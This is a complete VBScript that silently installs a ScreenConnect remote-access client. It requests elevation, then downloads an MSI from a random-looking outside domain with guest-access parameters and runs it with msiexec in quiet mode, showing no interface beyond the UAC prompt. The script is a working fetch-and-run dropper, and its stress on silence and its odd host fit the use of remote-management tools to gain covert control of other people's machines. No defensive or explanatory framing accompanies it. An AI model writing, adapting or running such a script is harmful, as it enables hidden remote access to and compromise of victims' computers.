' ScreenConnect Silent Installation Script
' Fully silent EXCEPT UAC if elevation is required

Option Explicit

' Relaunch as admin if not elevated
If WScript.Arguments.Length = 0 Then
    CreateObject("Shell.Application").ShellExecute _
        "wscript.exe", _
        """" & WScript.ScriptFullName & """ elevated", _
        "", "runas", 0
    WScript.Quit
End If

' ------------------ CONFIG ------------------
Dim msiUrl, destPath, destFolder, logFile
msiUrl     = "https://admin.sevfrtdxs.com/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest&t=RADO-X-INC"
destFolder = "C:\Windows\Temp"
destPath   = destFolder & "\ScreenConnect.ClientSetup.msi"
logFile    = destFolder & "\ScreenConnect_Install.log"
' --------------------------------------------

Dim fso, shell, http, stream, returnCode

' Logging function (silent)
Sub LogMessage(msg)
    On Error Resume Next
    Dim logStream
    Set logStream = CreateObject("Scripting.FileSystemObject") _
        .OpenTextFile(logFile, 8, True)
    logStream.WriteLine Now & " - " & msg
    logStream.Close
    On Error GoTo 0
End Sub

LogMessage "=== Silent ScreenConnect Install Started ==="

Set fso   = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")

' Ensure temp folder exists
If Not fso.FolderExists(destFolder) Then
    fso.CreateFolder destFolder
End If

' Remove existing MSI
If fso.FileExists(destPath) Then
    fso.DeleteFile destPath, True
End If

' Download MSI silently
Set http = CreateObject("WinHttp.WinHttpRequest.5.1")
http.Open "GET", msiUrl, False
http.Send

If http.Status <> 200 Then
    LogMessage "ERROR: Download failed. HTTP " & http.Status
    WScript.Quit 1
End If

Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write http.ResponseBody
stream.SaveToFile destPath, 2
stream.Close

If Not fso.FileExists(destPath) Then
    LogMessage "ERROR: MSI not saved"
    WScript.Quit 1
End If

LogMessage "MSI downloaded successfully"

' Silent MSI install (no UI)
Dim cmd
cmd = "msiexec /i """ & destPath & """ /qn /norestart /l*v """ & _
      destFolder & "\ScreenConnect_MSI.log"""

returnCode = shell.Run(cmd, 0, True)

LogMessage "MSI exited with code: " & returnCode

' Exit silently with installer code
WScript.Quit returnCode
